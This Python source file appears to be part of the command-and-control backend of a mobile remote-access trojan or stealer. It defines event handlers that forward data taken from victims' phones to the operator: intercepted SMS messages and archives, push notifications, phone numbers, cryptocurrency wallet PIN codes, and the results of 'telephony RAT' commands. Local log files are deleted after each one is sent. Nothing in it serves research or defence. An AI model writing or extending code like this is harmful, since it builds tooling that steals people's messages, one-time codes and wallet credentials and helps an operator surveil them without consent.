from app.models.complex import (
    PhoneNumberInterception, SmsArchiveInterception, DcWalletPinCodeFinding, SmsInterception,
    UnsuccessfulSendingSms, PushInterception, ExecutionTelephonyRatCommand
)

from app.services.core.events.core.event import ClientEvent
from app.support.notifier.log_creators.message_creator import LogMessageCreator
from app.support.notifier.log_creators.file_creator import LogFileCreator
from app.support.notifier.sender import LogSender


class OnSmsArchiveIntercepted(ClientEvent):
    async def send_notification(self, creator: LogMessageCreator, sender: LogSender) -> None:
        text = creator.sms_archive_interception()
        model = SmsArchiveInterception(**self._client_data)
        log_file_path = LogFileCreator.create_sms_archive_interception_file(model)

        await sender.telephony_archive_interception(text, log_file_path)
        LogFileCreator.try_delete(log_file_path)


class OnDcWalletPinCodeFound(ClientEvent):
    async def send_notification(self, creator: LogMessageCreator, sender: LogSender) -> None:
        model = DcWalletPinCodeFinding(**self._client_data)
        text = creator.dc_wallet_pin_code_finding(model)
        await sender.general(text)


class OnSmsIntercepted(ClientEvent):
    async def send_notification(self, creator: LogMessageCreator, sender: LogSender) -> None:
        model = SmsInterception(**self._client_data)
        text = creator.sms_interception(model)
        await sender.sms_interception(text)


class OnSmsWasSentUnsuccessfully(ClientEvent):
    async def send_notification(self, creator: LogMessageCreator, sender: LogSender) -> None:
        model = UnsuccessfulSendingSms(**self._client_data)
        text = creator.unsuccessful_sending_sms(model)
        await sender.general(text, True)


class OnPushIntercepted(ClientEvent):
    async def send_notification(self, creator: LogMessageCreator, sender: LogSender) -> None:
        model = PushInterception(**self._client_data)
        text = creator.push_interception(model)
        await sender.push_interception(text)


class OnTelephonyRatCommandExecuted(ClientEvent):
    async def send_notification(self, creator: LogMessageCreator, sender: LogSender) -> None:
        model = ExecutionTelephonyRatCommand(**self._client_data)
        text = creator.execution_telephony_rat_command(model)
        await sender.general(text)


class OnPhoneNumberIntercepted(ClientEvent):
    async def send_notification(self, creator: LogMessageCreator, sender: LogSender) -> None:
        model = PhoneNumberInterception(**self._client_data)
        text = creator.phone_number_interception(model)
        await sender.phone_number_interception(text, model.countryName)
